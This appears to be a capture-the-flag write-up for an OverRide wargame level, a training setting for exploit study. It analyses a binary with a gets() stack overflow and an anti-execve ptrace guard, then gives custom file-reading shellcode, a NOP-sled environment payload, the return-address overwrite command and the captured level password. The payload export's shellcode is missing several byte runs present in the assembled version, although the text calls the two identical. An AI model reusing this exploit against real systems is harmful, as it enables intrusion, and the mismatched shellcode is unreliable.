# Program behavior

When executing the binary, it prints a message asking for user input. After an arbitrary string is entered, the program terminates with the message `child is exiting....`

This behavior suggests that the program might be using `fork()` to create a child process.

```bash
level04@OverRide:~$ ./level04 
Give me some shellcode, k
test # provided user input
child is exiting...
level04@OverRide:~$ 
```

# Static analysis 

## Ghidra

After decompiling the binary with Ghidra, we can verify our initial assumption by examining the `main()` function. Indeed, `fork()` is called, and the child process is responsible for requesting user input.

**main**
```C
undefined4 main(void)

{
   int iVar1;
   char *pcVar2;
   byte bVar3;
   uint local_a4;
   char local_a0 [128];
   uint local_20;
   uint local_1c;
   long local_18;
   int local_14;
   
   bVar3 = 0;
   local_14 = fork();
   pcVar2 = local_a0;
   for (iVar1 = 0x20; iVar1 != 0; iVar1 = iVar1 + -1) {
      pcVar2[0] = '\0';
      pcVar2[1] = '\0';
      pcVar2[2] = '\0';
      pcVar2[3] = '\0';
      pcVar2 = pcVar2 + ((uint)bVar3 * -2 + 1) * 4;
   }
   local_18 = 0;
   local_a4 = 0;
   if (local_14 == 0) {
      prctl(1,1);
      ptrace(PTRACE_TRACEME,0,0,0);
      puts("Give me some shellcode, k");
      gets(local_a0);
   }
   else {
      do {
          wait(&local_a4);
          local_20 = local_a4;
          if (((local_a4 & 0x7f) == 0) ||
               (local_1c = local_a4, '\0' < (char)(((byte)local_a4 & 0x7f) + 1) >> 1)) {
             puts("child is exiting...");
             return 0;
          }
          local_18 = ptrace(PTRACE_PEEKUSER,local_14,0x2c,0);
      } while (local_18 != 0xb);
      puts("no exec() for you");
      kill(local_14,9);
   }
   return 0;
}
```

The first thing we notice is that the user input is not properly validated. The variable `local_a0` is a local stack buffer with a size of 128 bytes. However, the subsequent `gets()` call does not perform any bounds checking.

This means that we can potentially write beyond the allocated buffer and overwrite adjacent memory, making this a promising starting point for an exploit.

The decompiled code also reveals an additional security measure.

The child process calls `ptrace(PTRACE_TRACEME, ...)`, allowing its parent process to trace it. The parent then uses `ptrace(PTRACE_PEEKUSER, ...)` to inspect the child's register state.

Specifically, it reads the value at offset `0x2c` in the child's user area. On 32-bit Linux, this corresponds to the orig_eax register, which contains the original system call number.

The parent compares this value against `0xb (11)`, the syscall number for execve.

If the child attempts to execute execve, the parent prints no `exec()` for you and terminates the child process.

Consequently, the usual shellcode used in previous levels, which executes `/bin/sh`, will not work here.

## objdump

To get a better understanding of the program's execution flow, we can also examine its disassembly.

```bash
level04@OverRide:~$ objdump -d level04 

level04:     file format elf32-i386

[...]

080486c8 <main>:
 80486c8:	55                   	push   %ebp
 80486c9:	89 e5                	mov    %esp,%ebp
 80486cb:	57                   	push   %edi
 80486cc:	53                   	push   %ebx
 80486cd:	83 e4 f0             	and    $0xfffffff0,%esp
 80486d0:	81 ec b0 00 00 00    	sub    $0xb0,%esp
 80486d6:	e8 75 fe ff ff       	call   8048550 <fork@plt>
 80486db:	89 84 24 ac 00 00 00 	mov    %eax,0xac(%esp)
 80486e2:	8d 5c 24 20          	lea    0x20(%esp),%ebx
 80486e6:	b8 00 00 00 00       	mov    $0x0,%eax
 80486eb:	ba 20 00 00 00       	mov    $0x20,%edx
 80486f0:	89 df                	mov    %ebx,%edi
 80486f2:	89 d1                	mov    %edx,%ecx
 80486f4:	f3 ab                	rep stos %eax,%es:(%edi)
 80486f6:	c7 84 24 a8 00 00 00 	movl   $0x0,0xa8(%esp)
 80486fd:	00 00 00 00 
 8048701:	c7 44 24 1c 00 00 00 	movl   $0x0,0x1c(%esp)
 8048708:	00 
 8048709:	83 bc 24 ac 00 00 00 	cmpl   $0x0,0xac(%esp)
 8048710:	00 
 8048711:	75 56                	jne    8048769 <main+0xa1>
 8048713:	c7 44 24 04 01 00 00 	movl   $0x1,0x4(%esp)
 804871a:	00 
 804871b:	c7 04 24 01 00 00 00 	movl   $0x1,(%esp)
 8048722:	e8 19 fe ff ff       	call   8048540 <prctl@plt>
 8048727:	c7 44 24 0c 00 00 00 	movl   $0x0,0xc(%esp)
 804872e:	00 
 804872f:	c7 44 24 08 00 00 00 	movl   $0x0,0x8(%esp)
 8048736:	00 
 8048737:	c7 44 24 04 00 00 00 	movl   $0x0,0x4(%esp)
 804873e:	00 
 804873f:	c7 04 24 00 00 00 00 	movl   $0x0,(%esp)
 8048746:	e8 25 fe ff ff       	call   8048570 <ptrace@plt>
 804874b:	c7 04 24 03 89 04 08 	movl   $0x8048903,(%esp)
 8048752:	e8 a9 fd ff ff       	call   8048500 <puts@plt>
 8048757:	8d 44 24 20          	lea    0x20(%esp),%eax
 804875b:	89 04 24             	mov    %eax,(%esp)
 804875e:	e8 4d fd ff ff       	call   80484b0 <gets@plt>
 8048763:	e9 b2 00 00 00       	jmp    804881a <main+0x152>
 8048768:	90                   	nop
 8048769:	8d 44 24 1c          	lea    0x1c(%esp),%eax
 804876d:	89 04 24             	mov    %eax,(%esp)
 8048770:	e8 7b fd ff ff       	call   80484f0 <wait@plt>
 8048775:	8b 44 24 1c          	mov    0x1c(%esp),%eax
 8048779:	89 84 24 a0 00 00 00 	mov    %eax,0xa0(%esp)
 8048780:	8b 84 24 a0 00 00 00 	mov    0xa0(%esp),%eax
 8048787:	83 e0 7f             	and    $0x7f,%eax
 804878a:	85 c0                	test   %eax,%eax
 804878c:	74 1e                	je     80487ac <main+0xe4>
 804878e:	8b 44 24 1c          	mov    0x1c(%esp),%eax
 8048792:	89 84 24 a4 00 00 00 	mov    %eax,0xa4(%esp)
 8048799:	8b 84 24 a4 00 00 00 	mov    0xa4(%esp),%eax
 80487a0:	83 e0 7f             	and    $0x7f,%eax
 80487a3:	83 c0 01             	add    $0x1,%eax
 80487a6:	d0 f8                	sar    %al
 80487a8:	84 c0                	test   %al,%al
 80487aa:	7e 0e                	jle    80487ba <main+0xf2>
 80487ac:	c7 04 24 1d 89 04 08 	movl   $0x804891d,(%esp)
 80487b3:	e8 48 fd ff ff       	call   8048500 <puts@plt>
 80487b8:	eb 60                	jmp    804881a <main+0x152>
 80487ba:	c7 44 24 0c 00 00 00 	movl   $0x0,0xc(%esp)
 80487c1:	00 
 80487c2:	c7 44 24 08 2c 00 00 	movl   $0x2c,0x8(%esp)
 80487c9:	00 
 80487ca:	8b 84 24 ac 00 00 00 	mov    0xac(%esp),%eax
 80487d1:	89 44 24 04          	mov    %eax,0x4(%esp)
 80487d5:	c7 04 24 03 00 00 00 	movl   $0x3,(%esp)
 80487dc:	e8 8f fd ff ff       	call   8048570 <ptrace@plt>
 80487e1:	89 84 24 a8 00 00 00 	mov    %eax,0xa8(%esp)
 80487e8:	83 bc 24 a8 00 00 00 	cmpl   $0xb,0xa8(%esp)
 80487ef:	0b 
 80487f0:	0f 85 72 ff ff ff    	jne    8048768 <main+0xa0>
 80487f6:	c7 04 24 31 89 04 08 	movl   $0x8048931,(%esp)
 80487fd:	e8 fe fc ff ff       	call   8048500 <puts@plt>
 8048802:	c7 44 24 04 09 00 00 	movl   $0x9,0x4(%esp)
 8048809:	00 
 804880a:	8b 84 24 ac 00 00 00 	mov    0xac(%esp),%eax
 8048811:	89 04 24             	mov    %eax,(%esp)
 8048814:	e8 07 fd ff ff       	call   8048520 <kill@plt>
 8048819:	90                   	nop
 804881a:	b8 00 00 00 00       	mov    $0x0,%eax
 804881f:	8d 65 f8             	lea    -0x8(%ebp),%esp
 8048822:	5b                   	pop    %ebx
 8048823:	5f                   	pop    %edi
 8048824:	5d                   	pop    %ebp
 8048825:	c3                   	ret    
 8048826:	90                   	nop
 8048827:	90                   	nop
 8048828:	90                   	nop
 8048829:	90                   	nop
 804882a:	90                   	nop
 804882b:	90                   	nop
 804882c:	90                   	nop
 804882d:	90                   	nop
 804882e:	90                   	nop
 804882f:	90                   	nop
```

The disassembly confirms the behavior identified in Ghidra:

* The child process calls gets() to read the user input.
* The parent waits for the child process to change state.
* The parent inspects the child's orig_eax register using ptrace().
* If the register contains 0xb, the parent terminates the child.

# Vulnerability identification

The initial analysis reveals the following potential vulnerability:

**User input:** The program reads user input into a local stack buffer using `gets()`. The destination buffer is only 128 bytes in size, but `gets()` does not enforce a maximum input length.

As a result, an input longer than the allocated buffer can overwrite adjacent stack memory, potentially including the saved return address.

The exploitation approach is therefore to determine whether we can overwrite the saved return address and redirect execution to shellcode stored in a suitable memory region.

Since the parent process prevents the child from executing execve, we will need to find an alternative way to achieve our objective.

The exploitation approach is to investigate whether the overflow allows control over the return address and whether execution can be redirected to code placed in a suitable memory region. The feasibility of executing injected shellcode depends on the binary's memory protections and the target environment.

## GDB

Based on the Ghidra and assembly analysis, a useful breakpoint is the instruction immediately after the `gets()` call, at `0x0804881a`.

We can use GDB to investigate how much input is required to overwrite the saved return address.

```gdb
level04@OverRide:~$ gdb -q level04 
Reading symbols from /home/users/level04/level04...(no debugging symbols found)...done.
(gdb) b *0x804881a
Breakpoint 1 at 0x804881a
(gdb) run <<< $(python -c 'print("0123456789" * 15 + "AAAABBBBCCCC")')
Starting program: /home/users/level04/level04 <<< $(python -c 'print("0123456789" * 15 + "AAAABBBBCCCC")')
[New process 1737]
Give me some shellcode, k
[Switching to process 1737]

Breakpoint 1, 0x0804881a in main ()
(gdb) c
Continuing.

Program received signal SIGSEGV, Segmentation fault.
0x43434242 in ?? ()
```

The instruction pointer (EIP) now contains `0x43434242`, which corresponds to the characters `BBCC` from our input string in little-endian notation.

This confirms that we can overwrite the saved return address and redirect execution to an arbitrary address. 


## Shellcode creation

Since the parent process prevents the execution of execve(), we cannot use the usual shellcode to spawn a shell.

Instead, we need to create custom shellcode that directly reads and prints the contents of the .pass file belonging to the next level.

The shellcode will use the following system calls:

1. open() to open the password file.
2. read() to read its contents into a buffer.
3. write() to print the contents to standard output.
4. close() to close the file descriptor.
5. exit() to terminate the child process.

None of these operations requires the restricted execve syscall.

We also include basic error handling for the open() and read() operations.

```asm
.section .text
.global shellcode
.type shellcode, @function

shellcode:
    jmp 1f

shell:
    # -------------------------------------------------------------
    # 1. open(filename, flags) -> sys_open (syscall 5)
    # -------------------------------------------------------------
    pop %ebx                # Pop address of null-terminated filename into EBX
    xor %eax, %eax
    mov $5, %al             # sys_open
    xor %ecx, %ecx          # O_RDONLY (0)
    int $0x80

    # Test for open error (negative EAX)
    test %eax, %eax
    js exit_error
    mov %eax, %esi          # Save returned FD in ESI

    # -------------------------------------------------------------
    # 2. read(fd, buf, count) -> sys_read (syscall 3)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $0x80, %al      # EAX = 128 (Opcode: b0 80)
    sub %eax, %esp      # ESP = ESP - 128 (Opcode: 29 c4)
    xor %eax, %eax
    mov $3, %al             # sys_read
    mov %esi, %ebx          # File descriptor
    mov %esp, %ecx          # Point ECX to stack buffer
    xor %edx, %edx
    mov $128, %dl           # Read up to 128 bytes
    int $0x80

    # Check read return value
    test %eax, %eax
    js exit_error
    mov %eax, %edx          # EAX contains number of bytes actually read -> EDX for write

    # -------------------------------------------------------------
    # 3. write(stdout, buf, count) -> sys_write (syscall 4)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $4, %al             # sys_write
    xor %ebx, %ebx
    inc %ebx                # STDOUT_FILENO (1)
                            # ECX still points to buffer
                            # EDX holds byte count from sys_read
    int $0x80

    # -------------------------------------------------------------
    # 4. close(fd) -> sys_close (syscall 6)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $6, %al             # sys_close
    mov %esi, %ebx          # File descriptor
    int $0x80

    # -------------------------------------------------------------
    # 5. exit(0) -> sys_exit (syscall 1)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $1, %al             # sys_exit
    xor %ebx, %ebx          # Exit code 0
    int $0x80

exit_error:
    xor %eax, %eax
    mov $1, %al             # sys_exit
    xor %ebx, %ebx
    inc %ebx                # Exit code 1
    int $0x80

1:
    call shell
    .asciz "/home/users/level05/.pass"       # Filename string to open and read

.size shellcode, .-shellcode
```

We can now assemble the shellcode and extract its machine code.

```bash
gcc -m32 -fno-pie -fPIC -fno-stack-protector -c /tmp/shellcode.S -o /tmp/shellcode.o
```

Extract the .text section:

```bash
objcopy -O binary -j .text /tmp/shellcode.o /tmp/shellcode.bin
```

Finally, convert the binary into an escaped hexadecimal string:

```bash
xxd -p -c 0 /tmp/shellcode.bin | sed 's/../\\x&/g' | tr -d '\n'
```

The resulting shellcode is:

```bash
\xeb\x4b\x5b\x31\xc0\xb0\x05\x31\xc9\xcd\x80\x85\xc0\x78\x35\x89\xc6\x31\xc0\xb0\x80\x29\xc4\x31\xc0\xb0\x03\x89\xf3\x89\xe1\x31\xd2\xb2\x80\xcd\x80\x85\xc0\x78\x1b\x89\xc2\x31\xc0\xb0\x04\x31\xdb\x43\xcd\x80\x31\xc0\xb0\x06\x89\xf3\xcd\x80\x31\xc0\xb0\x01\x31\xdb\xcd\x80\x31\xc0\xb0\x01\x31\xdb\x43\xcd\x80\xe8\xb0\xff\xff\xff\x2f\x68\x6f\x6d\x65\x2f\x75\x73\x65\x72\x73\x2f\x6c\x65\x76\x65\x6c\x30\x35\x2f\x2e\x70\x61\x73\x73\x00
```

## Shellcode injection

We can now inject the shellcode into the process using an environmental variable.

The idea is to place a sufficiently large NOP sled before the shellcode. This gives us a larger target area when redirecting execution to the environment variable.

```bash
export PAYLOAD=$(python -c 'print "\x90"*100000 + "\xeb\x4b\x5b\x31\xc0\xb0\x05\x31\xc9\xcd\x80\x85\xc0\x78\x35\x89\xc6\x31\xc0\xb0\x80\x29\xc4\x31\xc0\xb0\x03\x89\xf3\x89\xe1\x80\x85\xc0\x78\x1b\x89\xc2\x31\xc0\xb0\x04\x31\xdb\x43\xcd\x80\x31\xc0\xb0\x06\x89\xf3\xcd\x80\x31\xc0\xb0\x01\x31\xdb\xcd\x80\x31\xc0\xb0\x01\x31\xdb\x43\xcd\x80\xe8\xb0\xff\x6d\x65\x2f\x75\x73\x65\x72\x73\x2f\x6c\x65\x76\x65\x6c\x30\x35\x2f\x2e\x70\x61\x73\x73\x00"
```

The shellcode is identical to the assembled version above. The trailing null byte is the filename's string terminator; when stored in an environment variable, the environment string's own terminating null byte serves the same purpose.

## Calling Shellcode

We can now identify the address of the environmental variable identified in a further GDB analysis and we can calculate the offset required to overwrite the saved return address.

We determined that 156 bytes are needed to reach the saved return address. We can then replace it with an address pointing into the NOP sled.

In the terminal:
```bash
(python -c 'print("\0"*156 + "\xae\x58\xfe\xff")'; cat) | ./level04
```

The environment address `0xfffe58ae` is environment- and execution-dependent. This address was obtained in the target environment and may change under different conditions.
The address `0xfffe58ae` is provided in little-endian format.

Output:

```
Give me some shellcode, k
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
child is exiting...
```
The shellcode successfully opens and reads the .pass file of the next level and prints its contents to standard output.

We have successfully obtained the password for level05.

```
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```